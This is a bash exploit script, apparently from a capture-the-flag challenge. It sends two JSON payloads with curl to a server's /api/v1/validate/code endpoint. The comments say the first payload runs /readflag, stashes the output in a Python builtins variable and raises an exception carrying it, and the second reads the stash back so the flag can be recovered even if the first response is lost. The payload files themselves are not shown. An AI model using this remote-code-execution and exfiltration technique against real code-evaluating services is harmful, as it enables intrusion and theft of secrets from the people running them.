#!/usr/bin/env bash
# Route B: exception message carrier plus a persistent in-process stash.
# b1 runs /readflag, stores stdout on builtins._LF_EXFIL, then raises with the
# same value. b2 reads it back from builtins, so the flag can still be pulled
# even if the first response body is swallowed or logged away. The stash lives
# in the server process, so b2 must hit the same worker (single process here).
# Usage: ./run_exfil_b.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"

echo "== b1 write =="
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_b1_validate_carrier_write.json" "$BASE/api/v1/validate/code"

echo
echo "== b2 read back =="
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_b2_validate_carrier_read.json" "$BASE/api/v1/validate/code"
